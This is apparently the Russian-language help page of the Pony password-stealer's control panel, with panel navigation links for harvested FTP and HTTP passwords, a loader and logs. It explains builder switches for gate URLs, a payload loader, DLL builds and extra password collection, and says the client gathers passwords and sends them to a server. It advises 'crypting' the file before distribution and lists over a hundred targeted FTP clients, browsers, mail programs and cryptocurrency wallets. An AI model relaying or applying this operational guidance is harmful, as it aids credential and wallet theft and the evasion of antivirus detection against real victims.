<li><b>-DOMAIN_LIST=</b> - список доменов, каждый домен должен быть разделен с помощью спец. символа \n, к примеру: -DOMAIN_LIST=http://host.com/gate.php\nhttp://host2.com/x/gate.php</li>
<li><b>-LOADER_LIST=</b> - список URL для лоадера (будет активирован автоматически при наличии URL), каждый URL должен быть разделен аналогично DOMAIN_LIST</li>
<li><b>-LOADER_EXECUTE_NEW_FILES_ONLY</b> - не запускать одинаковые файлы дважды</li>
<li><b>-DISABLE_MODULE=</b> - исключить из билда определенный модуль дешифровки (все названия модулей можно увидеть в файле PonySrc\FTPClients.asm), к примеру: -DISABLE_MODULE=MODULE_OPERA</li>
<li><b>-DLL_MODE</b> - использовать метод сборки в виде Dll-библиотеки</li>
<li><b>-COLLECT_HTTP</b> - дополнительно собирать и HTTP/HTTPS пароли</li>
<li><b>-COLLECT_EMAIL</b> - дополнительно собирать и E-mail пароли</li>
<li><b>-UPLOAD_RETRIES=N</b> - количество (N) попыток отправить отчет, если значение не указано, то по умолчанию используются 2 попытки</li>
</ul>
<br><h4>Клиент "Pony.exe"</h4><br>
Задача <b>"Pony.exe"</b> - собрать пароли с компьютера и отправить их на сервер для последующей обработки.
<br><br>
Работает на всех версиях Windows, начиная с Win98, включая серверные. Поддерживается работа в режиме x86 и x64.
Программа нормально отрабатывает при запуске с правами администратора или пользователя.
<br><br>
Перед распространением файл желательно почистить и криптануть.
<br><br>
Реализована мгновенная дешифровка сохраненных паролей для следующих программ:
<ul>
<li>System Info<li>FAR Manager<li>Total Commander<li>WS_FTP<li>CuteFTP<li>FlashFXP<li>FileZilla<li>FTP Commander<li>BulletProof FTP<li>SmartFTP<li>TurboFTP<li>FFFTP<li>CoffeeCup FTP / Sitemapper<li>CoreFTP<li>FTP Explorer<li>Frigate3 FTP<li>SecureFX<li>UltraFXP<li>FTPRush<li>WebSitePublisher<li>BitKinex<li>ExpanDrive<li>ClassicFTP<li>Fling<li>SoftX<li>Directory Opus<li>FreeFTP / DirectFTP<li>LeapFTP<li>WinSCP<li>32bit FTP<li>NetDrive<li>WebDrive<li>FTP Control<li>Opera<li>WiseFTP<li>FTP Voyager<li>Firefox<li>FireFTP<li>SeaMonkey<li>Flock<li>Mozilla<li>LeechFTP<li>Odin Secure FTP Expert<li>WinFTP<li>FTP Surfer<li>FTPGetter<li>ALFTP<li>Internet Explorer<li>Dreamweaver<li>DeluxeFTP<li>Google Chrome<li>Chromium / SRWare Iron<li>ChromePlus<li>Bromium (Yandex Chrome)<li>Nichrome<li>Comodo Dragon<li>RockMelt<li>K-Meleon<li>Epic<li>Staff-FTP<li>AceFTP<li>Global Downloader<li>FreshFTP<li>BlazeFTP<li>NETFile<li>GoFTP<li>3D-FTP<li>Easy FTP<li>Xftp<li>FTP Now<li>Robo-FTP<li>LinasFTP<li>Cyberduck<li>Putty<li>Notepad++<li>CoffeeCup Visual Site Designer<li>FTPShell<li>FTPInfo<li>NexusFile<li>FastStone Browser<li>CoolNovo<li>WinZip<li>Yandex.Internet / Ya.Browser<li>MyFTP<li>sherrod FTP<li>NovaFTP<li>Windows Mail<li>Windows Live Mail<li>Becky!<li>Pocomail<li>IncrediMail<li>The Bat!<li>Outlook<li>Thunderbird<li>FastTrackFTP<li>Bitcoin<li>Electrum<li>MultiBit<li>FTP Disk<li>Litecoin<li>Namecoin<li>Terracoin<li>Bitcoin Armory<li>PPCoin (Peercoin)<li>Primecoin<li>Feathercoin<li>NovaCoin<li>Freicoin<li>Devcoin<li>Frankocoin<li>ProtoShares<li>MegaCoin<li>Quarkcoin<li>Worldcoin<li>Infinitecoin<li>Ixcoin<li>Anoncoin<li>BBQcoin<li>Digitalcoin<li>Mincoin<li>Goldcoin<li>Yacoin<li>Zetacoin<li>Fastcoin<li>I0coin<li>Tagcoin<li>Bytecoin<li>Florincoin<li>Phoenixcoin<li>Luckycoin<li>Craftcoin<li>Junkcoin</ul>
</div>
﻿ </div>
 </div>
 <div class=push></div>
</div>
 <div class=footer>
 <div id=foot>
 <ul class=links>
 <li><a href=home.php>Главная</a> | </li>
 <li><a href=ftp.php>FTP пароли</a> | </li>
 <li><a href=http.php>HTTP пароли</a> | </li>
 <li><a href=other.php>Другие</a> | </li>
 <li><a href=stats.php>Статистика</a> | </li>
 <li><a href=loader.php>Лоадер</a> | </li>
 <li><a href=log.php>Логи</a> | </li>
 <li><a href=reports.php>Отчеты</a> | </li>
 <li><a href=admin.php>Управление</a> | </li>
 <li><a href=help.php>Помощь</a> | </li>
 <li><a href=index.php>Выход</a></li>
 </ul>
 </div>
 </div>
﻿